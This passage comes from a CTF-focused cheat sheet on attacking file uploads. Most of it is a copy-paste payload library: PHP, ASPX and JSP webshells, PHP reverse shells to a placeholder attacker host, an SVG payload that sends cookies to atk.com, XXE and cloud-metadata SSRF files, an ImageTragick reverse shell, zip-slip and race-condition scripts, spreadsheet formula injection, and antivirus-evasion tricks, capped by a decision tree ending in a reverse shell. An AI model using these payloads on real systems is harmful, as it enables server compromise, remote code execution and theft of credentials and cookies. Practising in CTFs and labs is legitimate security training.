```

### 15.6 GCS / Azure equivalents

Same patterns. Azure Blob has SAS URLs; GCS has signed URLs.

---

## 16. AV / scan bypass

### 16.1 EICAR test (always rejected — sanity check)

```
X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*
```

If accepted → no AV. If rejected → AV is on.

### 16.2 Encoding-based bypass

- gzip the webshell, server may scan decompressed only at some layers.
- base64 it, decode in shell via `eval(base64_decode(...))`.
- Polyglot file (`GIF89a;<?php ...?>`).

### 16.3 String-split bypass

```php
<?php $a='sys'; $b='tem'; $c=$a.$b; $c($_GET[0]);?>
```

YARA rule for `system(` misses.

### 16.4 Obfuscation

```php
<?php
$_GET['p']($_GET['c']);
?>
```

URL: `?p=system&c=id`. No `eval` or `system` keyword in source.

---

## 17. CSV / TSV / spreadsheet injection (adjacent)

When uploaded CSV is opened in Excel/Google Sheets by an admin/user:

```
=cmd|'/C calc'!A1
=2+5+cmd|'/C powershell -enc <b64>'!A0
=HYPERLINK("http://atk.com/?"&A1,"click")
@SUM(cmd|'/C calc'!A0)
+cmd|'/C calc'!A0
-cmd|'/C calc'!A0
```

Or just CSV-injection into a cell that ends up in a Google Sheet rendered on a web page → DOM XSS if not escaped.

---

## 18. Recent hard-CTF upload archetypes (2023–2026)

1. **`.phar` upload bypassing `.php` denylist** — Apache executes phar as PHP; deserialization-on-read also bites.
2. **GIF/PHP polyglot defeating `file` magic check** — `GIF89a;<?php ...`.
3. **Nginx path-info `/uploads/x.jpg/x.php`** — `cgi.fix_pathinfo=1` chain.
4. **`.htaccess` upload remapping `.jpg` → PHP handler** — when extension allowlist for content but `.htaccess` not blocked.
5. **`.user.ini` + `auto_prepend_file`** — modern PHP-FPM equivalent.
6. **web.config upload to IIS** → Soroush Dalili-style ASP eval.
7. **Image-resize-resistant PHP-in-pixels** payload defeating GD-resize strip.
8. **SVG XXE on profile picture → IMDS** via server-side conversion.
9. **DOCX upload → XXE in `word/document.xml`** via Apache POI processor.
10. **Zip-slip into `/etc/cron.d/x`** via tar/zip extraction.
11. **Symlink-in-tar to `/etc/shadow`** read after extraction.
12. **ImageTragick (CVE-2016-3714)** still seen — MVG/SVG with delegate args.
13. **WebP CVE-2023-4863** crafted file crashing image lib → exploited for RCE.
14. **ExifTool CVE-2021-22204** Perl RCE via crafted DjVu in JPEG.
15. **PDF JS** XSS in `pdf.js` rendering admin context.
16. **Macro DOCM** auto-exec on admin bot opening.
17. **Race: AV scans → deletes → race window** to fetch shell URL.
18. **S3 pre-signed PUT with Content-Type override** → upload `.html` as `image/jpeg` route but served as HTML.
19. **OOXML formula injection** in CSV/XLSX read by admin in Excel → command.
20. **Filename path traversal to overwrite `composer.json`** → `composer install` hook RCE.
21. **JSP upload to Tomcat WEB-INF** for stealth shell.
22. **CVE-2023-36664 Ghostscript** via crafted EPS in PDF → RCE.
23. **`.htaccess` `Options +Indexes` → directory listing leak** chained with random-filename upload.
24. **Container-escape via uploaded ELF** when upload dir is on a shared volume.
25. **GraphQL multipart upload XXE** (cross-listed with graphql.md / xxe.md).

---

## 19. Tools

| Tool                       | Use                                                              |
|----------------------------|------------------------------------------------------------------|
| **Burp Repeater + Intruder** | Manual upload retry loop. The workhorse.                       |
| **Burp Upload Scanner**     | Active-scan extension that tries common bypasses.               |
| **fuxploider**              | Automated upload-bypass scanner.                                |
| **exiftool**                | Inject PHP into image metadata.                                 |
| **php-jpeg-injector**       | Tool for embedding PHP in JPEG.                                 |
| **GdpngPolyglot**           | GD-resize-resistant PNG polyglot.                                |
| **zip-slip-vulnerability** (Snyk) | Test extraction libraries.                                |
| **PoCorGTFO polyglots**     | Hand-crafted polyglots reference.                                |
| **wfuzz / ffuf**            | Brute-force final URL when server renames.                      |
| **PayloadsAllTheThings/Upload Insecure Files** | Comprehensive payload list.                  |
| **HackTricks /pentesting-web/file-upload** | Reference.                                       |
| **PortSwigger Web Security Academy — File Upload labs** | 7 labs.                              |
| **CTF revshells.com**       | Quick rev-shell payload generator (offline mirror useful).      |
| **InQL** + **Burp Param Miner** | Find hidden upload endpoints.                              |

---

## 20. Decision tree (top-down per challenge)

```
Upload form found?
├─ NO  → look for /upload, /import, /avatar, header-based (X-Filename), JSON base64 body
└─ YES → upload benign jpg → confirm save + reachable URL
         ↓
         Try s.php with PHP content → blocked?
         ├─ NO  → fetch the URL → if PHP runs → DONE → webshell → reverse shell
         └─ YES → §1.2 read error to identify filter
                  ↓
                  Extension filter? → §3 alternate extensions
                  MIME filter? → §4 fake Content-Type
                  Magic-byte filter? → §5 polyglot (GIF+PHP)
                  Image processor resizes? → §5.8 GD-resistant payload
                  Renamed to random? → §1.4 reachability, brute-force, or read response
                  Stored outside webroot? → need LFI or processing chain
                  ↓
                  Still blocked?
                  Try .htaccess / .user.ini / web.config upload (§6)
                  Try SVG XXE / XSS (§8)
                  Try zip-slip (§9)
                  Try DOCX/XLSX XXE (xxe.md §9)
                  Try ImageMagick/GhostScript/ExifTool CVE (§7)
                  Try race condition (§14)
                  Try path-traversal filename (§11)
                  Try unicode/null-byte tricks (§11.4)
                  ↓
                  Got webshell? → run reverse shell to attacker → flag
                  Got XXE/XSS? → chain to file read / cookie theft → flag
                  Got file-write-anywhere? → /etc/cron.d, .ssh/authorized_keys, composer.json
                  Got SSRF? → cloud metadata → flag
```

---

## 21. Defense → bypass quick map

| Defense                                          | Bypass                                                   |
|--------------------------------------------------|----------------------------------------------------------|
| Extension regex denylist (`*.php$`)              | `.phtml`, `.phar`, `.php5`, `.PHP`, double-ext, null-byte |
| Extension regex allowlist (`*.jpg`)              | `.htaccess`/`.user.ini`/`web.config` upload, polyglot if also writes raw  |
| MIME check (`Content-Type`)                       | Lie in multipart header                                   |
| Magic-byte check (`file`)                         | Polyglot — prepend `GIF89a;` or use exiftool             |
| Both MIME + extension                             | Polyglot with correct extension alias (`.phtml` w/ GIF89a) |
| Image-library re-encode (defeats polyglot)        | GD-resistant pixel-encoded payload                        |
| Random-rename to `<sha256>.<ext>`                 | Need response to know name; or LFI                       |
| Web-root denied write                             | LFI on processed file; or .htaccess to enable exec in writable dir |
| AV scan                                           | Polyglot, obfuscation, string-split, gzip                |
| Path-traversal stripped (`..`)                   | Encoded `%2e%2e`, double-encode, mixed slash             |
| `move_uploaded_file()` (PHP)                      | This check fails if you don't go through HTTP — but you always do |
| `mime_content_type()` PHP                         | Same as magic-byte; polyglot bypasses                    |
| Server processes file then deletes                 | Race                                                      |
| Storage off-domain (S3)                            | Pivot to XSS via Content-Type / SVG                       |

---

## 22. Payload library (copy-paste)

### 22.1 PHP webshells (minimal)

```php
<?php system($_GET[0]);?>
<?php passthru($_GET[0]);?>
<?php echo `$_GET[0]`;?>
<?=`$_GET[0]`?>
<?php @eval($_POST['c']);?>
<?php @$p=$_GET[chr(99)];@eval($p);?>
```

### 22.2 PHP reverse shell

```php
<?php exec("/bin/bash -c 'bash -i >& /dev/tcp/ATK/9999 0>&1'");?>
```

### 22.3 PHP file-write helper (for later persistence)

```php
<?php file_put_contents('/tmp/s.sh','#!/bin/bash\nbash -i >& /dev/tcp/ATK/9999 0>&1');chmod('/tmp/s.sh',0755);exec('/tmp/s.sh &');?>
```

### 22.4 GIF + PHP polyglot

```
GIF89a;
<?php system($_GET[0]);?>
```

Save as `s.gif`, `s.gif.php`, or `.phtml`. `file` reports `image/gif`.

### 22.5 JPEG + PHP via exiftool

```bash
cp cat.jpg s.jpg
exiftool -Comment='<?php system($_GET[0]);?>' s.jpg
# rename if needed
mv s.jpg s.phtml
```

### 22.6 PNG + PHP via exiftool

```bash
cp cat.png s.png
exiftool -Comment='<?php system($_GET[0]);?>' s.png
mv s.png s.phtml
```

### 22.7 `.htaccess`

```
AddType application/x-httpd-php .jpg
AddHandler application/x-httpd-php .jpg
# or:
<FilesMatch "shell">
  SetHandler application/x-httpd-php
</FilesMatch>
```

### 22.8 `.user.ini` (PHP-FPM)

```ini
auto_prepend_file = "/var/www/html/uploads/cat.jpg"
```

### 22.9 `web.config` (IIS)

```xml
<?xml version="1.0" encoding="UTF-8"?>
<configuration>
  <system.webServer>
    <handlers accessPolicy="Read, Script, Write">
      <add name="web_config" path="*.config" verb="*" modules="IsapiModule" scriptProcessor="%windir%\system32\inetsrv\asp.dll" resourceType="Unspecified" requireAccess="Write" preCondition="bitness64" />
    </handlers>
    <security>
      <requestFiltering>
        <fileExtensions>
          <remove fileExtension=".config" />
        </fileExtensions>
        <hiddenSegments>
          <remove segment="web.config" />
        </hiddenSegments>
      </requestFiltering>
    </security>
  </system.webServer>
</configuration>
<%@ Language="JScript"%><%eval(Request.Item["c"])%>
```

### 22.10 ASPX webshell

```aspx
<%@ Page Language="C#"%>
<%@ Import Namespace="System.Diagnostics"%>
<%
var p=new Process();
p.StartInfo.FileName="cmd";
p.StartInfo.Arguments="/c "+Request["c"];
p.StartInfo.RedirectStandardOutput=true;
p.StartInfo.UseShellExecute=false;
p.Start();
Response.Write("<pre>"+p.StandardOutput.ReadToEnd()+"</pre>");
%>
```

### 22.11 JSP webshell

```jsp
<%@ page import="java.util.*,java.io.*"%>
<%
String c=request.getParameter("c");
if(c!=null){
  Process p=Runtime.getRuntime().exec(new String[]{"bash","-c",c});
  BufferedReader br=new BufferedReader(new InputStreamReader(p.getInputStream()));
  String l; while((l=br.readLine())!=null) out.println(l);
}
%>
```

### 22.12 SVG XSS

```xml
<?xml version="1.0" standalone="no"?>
<svg xmlns="http://www.w3.org/2000/svg" onload="fetch('http://atk.com/?'+document.cookie)">
  <script>alert(document.domain)</script>
</svg>
```

### 22.13 SVG XXE

```xml
<?xml version="1.0" standalone="yes"?>
<!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<svg xmlns="http://www.w3.org/2000/svg" width="500" height="500">
  <text x="10" y="40" font-size="16">&xxe;</text>
</svg>
```

### 22.14 SVG SSRF

```xml
<svg xmlns="http://www.w3.org/2000/svg">
  <image href="http://169.254.169.254/latest/meta-data/iam/security-credentials/" width="500" height="500"/>
</svg>
```

### 22.15 ImageTragick (MVG)

```
push graphic-context
viewbox 0 0 640 480
fill 'url(https://example.com/image.jpg"|bash -c "bash -i >& /dev/tcp/atk/9999 0>&1)'
pop graphic-context
```

Save as `s.mvg` or `s.svg`; upload to "avatar".

### 22.16 Zip-slip Python

```python
import zipfile
z = zipfile.ZipFile('zs.zip','w')
z.writestr('../../../var/www/html/s.php','<?php system($_GET[0]);?>')
z.close()
```

### 22.17 Tar symlink

```bash
ln -s /etc/passwd link
tar cf payload.tar link        # symlink stored, not contents
```

### 22.18 Burp multipart bypass template

```http
POST /upload HTTP/1.1
Host: target.com
Content-Type: multipart/form-data; boundary=----X
Content-Length: NNN

------X
Content-Disposition: form-data; name="file"; filename="s.phtml"
Content-Type: image/gif

GIF89a;
<?php system($_GET[0]);?>
------X--
```

Permutation matrix to throw:

```
filename="s.php"
filename="s.PHP"
filename="s.phtml"
filename="s.phar"
filename="s.php5"
filename="s.pht"
filename="s.php3"
filename="s.php.jpg"
filename="s.jpg.php"
filename="s.php\x00.jpg"
filename="s.php%00.jpg"
filename="s.php;.jpg"
filename="s.php/.jpg"
filename="s.php."
filename="s.php "
filename="s.php\r\n.jpg"
filename="../../../../var/www/html/s.php"
filename="s.config"      ← IIS web.config
filename=".htaccess"     ← Apache
filename=".user.ini"     ← PHP-FPM
```

### 22.19 Race condition Python

```python
import requests, threading
def up():
    requests.post(URL, files={'f':('s.php','<?php phpinfo();?>')})
def get():
    while True:
        r = requests.get('https://target.com/uploads/s.php')
        if 'phpinfo' in r.text: print('hit'); break
threading.Thread(target=get).start()
[threading.Thread(target=up).start() for _ in range(50)]
```

### 22.20 Image-resize-resistant PHP-PNG

Use **github.com/synacktiv/Php_jpg_payload** or similar. PHP code is embedded in pixel data with redundancy → survives downscale + recompress. Generate offline; upload as `cat.png` w/ trick extension.

### 22.21 XLSX formula injection cell

```
=cmd|'/C calc'!A1
@SUM(1+9)*cmd|'/C calc'!A0
=HYPERLINK("http://atk/?"&A1,"click")
=2+5+cmd|'/C powershell -enc <base64>'!A0
```

### 22.22 PDF + JS

```
%PDF-1.4
1 0 obj
<</OpenAction <</S /JavaScript /JS (app.alert('XSS'); /* fetch cookies via app object */)>>>>
endobj
%%EOF
```

### 22.23 Path-traversal filename to nuke config

```
filename="../../../../../var/www/html/index.php"
content: <?php system($_GET[0]);?>
```

Overwrite the existing entry point (when writable).

---

## 23. Pre-attack recon checklist (every challenge)

1. **Identify upload endpoints** — primary form, secondary (avatar/banner/import), header-based, base64 in JSON.
2. **Upload benign image** → confirm save + reachability.
3. **Read response carefully** — does it leak filename? rename pattern? path?
4. **Identify storage** — webroot? `/tmp`? S3? Database?
5. **Identify parser stack** — Apache/Nginx/IIS/Tomcat. Determines which extensions execute.
6. **Test filter type** — extension allowlist? MIME? magic byte? combination?
7. **Test all extension bypass variants** (§3).
8. **Test polyglot** (§5).
9. **Test `.htaccess`/`.user.ini`/`web.config`** (§6).
10. **Test SVG XXE/XSS** (§8).
11. **Test ZIP/TAR if archive accepted** (§9).
12. **Look for image processing** — ImageMagick/GD/Pillow → CVE chain (§7).
13. **Look for race** — file deleted after scan? (§14)
14. **Check filename uniqueness** — can two users overwrite same path?
15. **Check destination URL** — is it predictable? Brute-forceable?
16. **Set up reverse-shell listener** before throwing payload.

---

## 24. One-request fingerprint spray

A single multipart batch that probes 8 surfaces at once is impractical — but you can do a **3-request probe** to fingerprint everything:

**Request 1**: benign `.jpg` — confirm storage + reachability + naming pattern.

**Request 2**: `s.php` with PHP content — read error → identify filter type.

**Request 3**: based on Request 2's error class, pick the right bypass:

- Extension regex → throw `.phtml/.phar/.php5/...`
- MIME check → spoof Content-Type
- Magic byte → polyglot
- Random-rename → response has URL/ID → brute-force or pull
- "Image processing failed" → SVG XXE / ImageTragick

You should know the filter in <3 requests.

---

## 25. Common gotchas & one-liners

- Client-side JS filters are **always bypassable** — just don't go through the form. Use Burp.
- The order of multipart parts can matter — some parsers read filename from one part, content from another. Try reordering.
- `Content-Disposition: filename="x"; filename="y"` — last-wins vs first-wins on different parsers.
- `Content-Type:` in the part header (not the request header) is what most filters check.
- `.phar` files are also **deserialization payloads** if the server ever does `phar://upload/x.phar` — chains to RCE even without exec.
- Apache + `mod_php` looks for the **rightmost known extension**. `.php.unknown` → executes as PHP (if `unknown` not registered).
- Nginx **does not** do that — it only routes by location regex.
- `.htaccess` directives only take effect if `AllowOverride` is set in the Apache config. Try anyway; CTF often leaves it open.
- `.user.ini` requires PHP-FPM and may take **300 seconds** to take effect (`user_ini.cache_ttl`). Patience.
- `web.config` upload in IIS is the high-paying CTF gold (Soroush Dalili).
- For SVG XSS: must be served as `Content-Type: image/svg+xml` and opened directly, not via `<img>` (img tag won't run JS).
- For polyglots: the `GIF89a;` header line MUST be followed by a newline before `<?php` — some parsers are strict.
- ImageMagick disables most delegates in `policy.xml` post-2016 — but CTF sometimes uses old version. Test.
- ExifTool runs on practically every "image" upload; CVE-2021-22204 still hits some.
- `file -i shell.jpg` locally to verify magic-byte before upload.
- The PHP-FPM `/status` and `/ping` endpoints sometimes expose configuration → know which extensions run.
- For random-renamed files: most renamers use timestamp + random. Brute-force with intruder + timestamp ±30s.
- Server-side filename normalization may LOWERCASE — `.PHP` becomes `.php`. Useful or harmful — test.
- LibreOffice headless on the server (for "docx-to-pdf" features) processes DOCX → XXE; same for OnlyOffice.
- `convert` from ImageMagick is invoked by countless apps without `-policy` flag.
- The `Content-Length` of the multipart part must match — otherwise parser fails before reaching your filename.
- Many CMS upload paths (`/wp-content/uploads/`, `/sites/default/files/`) are world-writable but may block `.php` at .htaccess.
- For S3 uploads: client signs the URL, but `Content-Type` is part of the signature; you can't change it after signing.
- Lots of bypasses require trailing `.` or space — these may be normalized by HTTP libraries before reaching the server. Use raw Burp to verify.
- `multipart/form-data` boundary string can include weird chars — sometimes useful to confuse parsers.
- **Always test re-uploading same filename twice** — second may overwrite first → potential race or escalation.
- The CTF flag is often at `/flag`, `/flag.txt`, `/root/flag`, `$FLAG` env. Webshell → `cat /flag`.

---

## 26. Sources / further reading (keep offline)

- **OWASP File Upload Cheat Sheet** — defender's view.
- **HackTricks /pentesting-web/file-upload** — comprehensive reference.
- **PayloadsAllTheThings/Upload Insecure Files** — payload library.
- **PortSwigger Web Security Academy — File Upload Vulnerabilities** (7 labs).
- **Soroush Dalili — "IIS shortname scanner"** + web.config research.
- **Orange Tsai — "Breaking Parser Logic"** (Apache/Nginx normalization).
- **Sukvinder Singh / RoboCop — `.htaccess` shell tricks**.
- **Snyk — "Zip Slip Vulnerability"**.
- **CVE-2016-3714 ImageTragick** original advisory.
- **CVE-2021-22204 ExifTool** Devcore writeup.
- **CVE-2023-4863 WebP** Google ITP writeup.
- **CVE-2023-36664 Ghostscript** writeup.
- **php-jpeg-injector** + **gd-image-php-bypass** GitHub.
- **Synacktiv — "PHP filter chains: file read from error-based oracle"**.
- **DefCon CTF / Real-World CTF / DiceCTF / SekaiCTF** archives.
- **HackTheBox**: search "file upload", "image polyglot", "imagemagick", "zip slip".
- **revshells.com** — reverse shell payload generator (download a copy for offline).
- **PortSwigger Top 10 Web Hacking Techniques** — upload bugs appear regularly.

---

**Print this. Drill the §1.1 7-stage probe ladder + §20 decision tree until you can fingerprint the filter and pick a bypass in <2 min. Hard upload CTF = the same parser you already know, behind one more extension/MIME/magic combo. The `GIF89a;<?php ?>` polyglot + `.phtml` bypass solves 70% of CTF uploads.**
